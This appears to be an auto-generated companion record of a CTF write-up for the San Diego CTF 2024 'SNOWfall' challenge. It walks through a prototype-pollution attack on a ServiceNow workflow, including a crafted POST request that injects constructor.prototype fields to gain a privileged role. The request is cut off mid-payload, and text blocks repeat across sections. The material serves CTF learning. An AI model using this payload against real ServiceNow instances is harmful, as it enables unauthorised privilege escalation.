# SNOWFail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-346687B4D2952EAD`
> Repository: siunam321/CTF-Writeups
> Original path: San-Diego-CTF-2024/Web/SNOWfall/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/San-Diego-CTF-2024/Web/SNOWfall/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** San Diego CTF 2024
**Difficulty:** 

## Description

1 solves / 500 points Difficulty: Medium Author: ahh Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

1 solves / 500 points Difficulty: Medium Author: ahh Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for SNOWFail and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Local Testing

## Tools

burpsuite, netcat, file, dig

## Phases

### enumeration: Enumeration

In this challenge, we'll first need to request a new account for the challenge's ServiceNow Utah PDI (Personal Developer Instance): Then we can login to the challenge's instance at https://dev258962.service-now.com/sp: In this challenge, we can get the flag at https://dev258962.service-now.com/flag: However, we currently don't have access on this page, which responses us with a 404 page. After poking around, we can find something interesting. If we go to "Service Catalog", we can see there's an

```bash
┌[siunam♥Mercury]-(~/ctf/San-Diego-CTF-2024/Web/SNOWfall)-[2024.05.13|18:24:28(HKT)]
└> wsrx connect wss://ctf.sdc.tf/api/proxy/0c14c592-a9dc-4da2-962b-d811b4c8e16d
2024-05-13T10:24:33.172052Z  INFO wsrx::cli::connect: Hi, I am not RX, RX is here -> 127.0.0.1:42255
2024-05-13T10:24:33.172089Z  WARN wsrx::cli::connect: wsrx will not report non-critical errors by default, you can set `RUST_LOG=wsrx=debug` to see more details.
```

### enumeration: Enumeration (command 2)

In this challenge, we'll first need to request a new account for the challenge's ServiceNow Utah PDI (Personal Developer Instance): Then we can login to the challenge's instance at https://dev258962.service-now.com/sp: In this challenge, we can get the flag at https://dev258962.service-now.com/flag: However, we currently don't have access on this page, which responses us with a 404 page. After poking around, we can find something interesting. If we go to "Service Catalog", we can see there's an

```bash
┌[siunam♥Mercury]-(~/ctf/San-Diego-CTF-2024/Web/calculator)-[2024.05.13|18:17:06(HKT)]
└> nc -n 127.0.0.1 42255
THIS SERVER IS JUST TO OBTAIN A CONNECTION.
PLEASE NOTE DOWN YOUR CREDENTIALS ONCE MADE.
PLEASE DO NOT MADE ADDITIONAL ACCOUNT REQUESTS UNLESS ABSOLUTELY NECESSARY.
IT IS NOT NEEDED FOR THE CHALLENGE, AND IT WILL SIMPLY GIVE YOU BACK THE SAME ACCOUNT RESET.
Please enter your team token: <REDACTED_SECRET>
Username: GZCTF_TEAM_249
Password: <REDACTED_SECRET>
```

### enumeration: Enumeration (command 3)

In this challenge, we'll first need to request a new account for the challenge's ServiceNow Utah PDI (Personal Developer Instance): Then we can login to the challenge's instance at https://dev258962.service-now.com/sp: In this challenge, we can get the flag at https://dev258962.service-now.com/flag: However, we currently don't have access on this page, which responses us with a 404 page. After poking around, we can find something interesting. If we go to "Service Catalog", we can see there's an

Documented artifact:
{
    "sysparm_quantity": "1",
    "variables":
    {
        "formatter": "true",
        "do_you_want_to_be_a_flag_holder": "Yes",
        "question_ctf_player_pickup_line": "Imagine Dragons deez nut on your face",
        "meta": "{\"time\":\"5/13/2024, 7:02:58 PM\",\"submitter\":\"884a802a830e82103f6120d0deaad322\",\"submitterName\":\"\"}",
        "question_color_palette_of_meal": "HSL(182, 65%, 34%)",
        "question_describe_food_taste": "My favorite food is a delectable buffer overflow, overwriting adjacent stego with savory shellcode.",
        "sdctf_share": "No",
        "question_toilet_flush": "67bfe283838646103f6120d0deaad371",
        "question_favorite_ice_shape": "ic_cube"
    },
    "sysparm_item_guid": "68ad6647838646103f6120d0deaad382",
    "get_portal_messages": "true",
    "sysparm_no_validation": "true",
    "engagement_channel": "sp",
    "referrer": "popular_items"
}

### analysis: Local Testing

In this challenge, we can download a file: In the README.md file, it teaches us how to setup a local environment that we can test on: After setting up our local environment and a new test_user user, we can now explore the provided updates (SNOWfall.xml)! The challenge's PDI: dev258962 My local testing environment PDI: dev254334 Now, we can inspect the SNOWfall update logs at /sys_update_set_list.do: Note: You can also view all the update logs in the SNOWfall.xml file, but it's gonna be very pain

```bash
┌[siunam♥Mercury]-(~/ctf/San-Diego-CTF-2024/Web/SNOWfall)-[2024.05.13|18:33:21(HKT)]
└> file SNOWfall.zip
SNOWfall.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/San-Diego-CTF-2024/Web/SNOWfall)-[2024.05.13|18:33:23(HKT)]
└> unzip SNOWfall.zip
Archive:  SNOWfall.zip
  inflating: README.md
  inflating: SNOWfall.xml
```

**Expected:** [...]
## How To Setup A Personal Developer Instance
- ServiceNow provides PDI's which allow you to have your own instance, identical to the one for this challenge
- You can create a free ServiceNow account, and follow the instructions here: 
    - https://developer.servicenow.com/dev.do#!/learn/learning-plans/utah/new_to_servicenow/app_store_learnv2_buildmyfirstapp_utah_personal_developer_instances
- Once you press Start Building, you will be sent to a similar instance like remote however you will have Admin permissions
- The SNOWfall.xml file is an Update Set, which can be imported into your instance to have the same configuration as the remote instance. 
    - Navigate to the following URL to import the Update Set:
        - [INSTANCE].service-now.com/sys_remote_update_set_list.do  
        - (Replace [INSTANCE] with your instance name)
    - Click on the Import Update Set from XML link
    - Choose the SNOWfall.xml file and press Upload
    - You will be navigated to the Update Set 
...

    
        [...]
        flag_home
        false

### analysis: Local Testing (command 2)

In this challenge, we can download a file: In the README.md file, it teaches us how to setup a local environment that we can test on: After setting up our local environment and a new test_user user, we can now explore the provided updates (SNOWfall.xml)! The challenge's PDI: dev258962 My local testing environment PDI: dev254334 Now, we can inspect the SNOWfall update logs at /sys_update_set_list.do: Note: You can also view all the update logs in the SNOWfall.xml file, but it's gonna be very pain

```javascript
function ifScript() {
    var now = new global.ServiceNowObjectUtils();
    var form_data = {}

    now.merge(form_data, JSON.parse(current.variables.meta));
    now.merge(form_data, current.variables)

    var ritm_data = {};
    now.merge(ritm_data, current);
    
    gs.info(JSON.stringify(form_data));
    var issues = [];
    
    // Validate form submission
    if (form_data.submitter != current.opened_by.sys_id) {
        issues.push('You don\'t seem to be the opener of this case.');
    }

    if (form_data.do_you_want_to_be_a_flag_holder !== 'Yes') {
        issues.push('You must want to be a flag holder.');
    }

    var HSLUtils = new global.HSLUtils();
    var colors = form_data.question_color_palette_of_meal.split('|');
    if (colors.length !== 4) {
        issues.push('You must select 4 colors.');
    }

    for (var i = 0; i  0) {
        workflow.scratchpad.issue_message = '\n' + issues.join('\n');
        workflow.scratchpad.issue_count = issues.length;
        return false;
    }

    return true;
}

answer = ifScript() ? 'yes' : 'no';
```

**Expected:** [...]
## How To Setup A Personal Developer Instance
- ServiceNow provides PDI's which allow you to have your own instance, identical to the one for this challenge
- You can create a free ServiceNow account, and follow the instructions here: 
    - https://developer.servicenow.com/dev.do#!/learn/learning-plans/utah/new_to_servicenow/app_store_learnv2_buildmyfirstapp_utah_personal_developer_instances
- Once you press Start Building, you will be sent to a similar instance like remote however you will have Admin permissions
- The SNOWfall.xml file is an Update Set, which can be imported into your instance to have the same configuration as the remote instance. 
    - Navigate to the following URL to import the Update Set:
        - [INSTANCE].service-now.com/sys_remote_update_set_list.do  
        - (Replace [INSTANCE] with your instance name)
    - Click on the Import Update Set from XML link
    - Choose the SNOWfall.xml file and press Upload
    - You will be navigated to the Update Set 
...

    
        [...]
        flag_home
        false

### analysis: Local Testing (command 3)

In this challenge, we can download a file: In the README.md file, it teaches us how to setup a local environment that we can test on: After setting up our local environment and a new test_user user, we can now explore the provided updates (SNOWfall.xml)! The challenge's PDI: dev258962 My local testing environment PDI: dev254334 Now, we can inspect the SNOWfall update logs at /sys_update_set_list.do: Note: You can also view all the update logs in the SNOWfall.xml file, but it's gonna be very pain

```javascript
function ifScript() {
    var GlideRecordUtil = new global.GlideRecordUtil();
    var RoleModUtils = new global.RoleModUtils();

    var gr = new GlideRecord('sys_user_has_role');
    gr.addQuery('role', '2831a114c611228501d4ea6c309d626d'); // admin
    gr.query();

    do {
        var user_role_obj = {};
        GlideRecordUtil.populateFromGR(user_role_obj, gr);
        if (user_role_obj.user == current.opened_by) {
            RoleModUtils.addRole(current.opened_by, 'c60206c2c30602102a53fdec05013190');
            workflow.scratchpad.admin_message = "lgtm, added flag_holder role";
            return true;
        }
    } while (gr.next());
    
    workflow.scratchpad.admin_message = "nah sorry, we have been getting too many requests, maybe we are being hacked or something... :O";
    return false;
}

answer = ifScript() ? 'yes' : 'no';
```

**Expected:** [...]
## How To Setup A Personal Developer Instance
- ServiceNow provides PDI's which allow you to have your own instance, identical to the one for this challenge
- You can create a free ServiceNow account, and follow the instructions here: 
    - https://developer.servicenow.com/dev.do#!/learn/learning-plans/utah/new_to_servicenow/app_store_learnv2_buildmyfirstapp_utah_personal_developer_instances
- Once you press Start Building, you will be sent to a similar instance like remote however you will have Admin permissions
- The SNOWfall.xml file is an Update Set, which can be imported into your instance to have the same configuration as the remote instance. 
    - Navigate to the following URL to import the Update Set:
        - [INSTANCE].service-now.com/sys_remote_update_set_list.do  
        - (Replace [INSTANCE] with your instance name)
    - Click on the Import Update Set from XML link
    - Choose the SNOWfall.xml file and press Upload
    - You will be navigated to the Update Set 
...

    
        [...]
        flag_home
        false

### exploitation: Exploitation

Armed with above information, we can finally get the flag by having the flag_holder role! To do so, we'll first jot down our user's sys_id and question_toilet_flush's value when we submit the application form. In my case, it's sys_id = <REDACTED_HASH>, question_toilet_flush = <REDACTED_HASH>. Note: Everyone's question_toilet_flush value is different, that's why you'll need to jot it down. Then, send the following POST request on the challenge's PDI: Remember rep

**Expected:** POST /api/sn_sc/v1/servicecatalog/items/a743658ac30202102a53fdec050131aa/order_now HTTP/1.1
Host: dev254334.service-now.com
Cookie: 
Content-Type: application/json;charset=utf-8
Content-Length: 757
X-Usertoken: 
X-Transaction-Source: Interface=Web,Interface-Name=SP,Interface-Type=Service Portal,Interface-SysID=81b75d3147032100ba13a5554ee4902b
X-Use-Polaris: false

{"sysparm_quantity":"1","variables":{"formatter":"true","do_you_want_to_be_a_flag_holder":"Yes","question_ctf_player_pickup_line":"anything","{\"time\":\"5/13/2024, 12:56:31 PM\",\"submitter\":\"884a802a830e82103f6120d0deaad322\",\"submitterName\":\"\",\"constructor\":{\"prototype\":{\"user\":\"\"}}}","question_color_palette_of_meal":"HSL(182, 65%, 34%) | HSL(45, 92%, 71%) | HSL(278, 45%, 63%) | HSL(94, 22%, 51%)","question_describe_food_taste":"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA","sdctf_share":"No","question_toilet_flush":"","question_fa

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `San-Diego-CTF-2024/Web/SNOWfall/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/San-Diego-CTF-2024/Web/SNOWfall/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
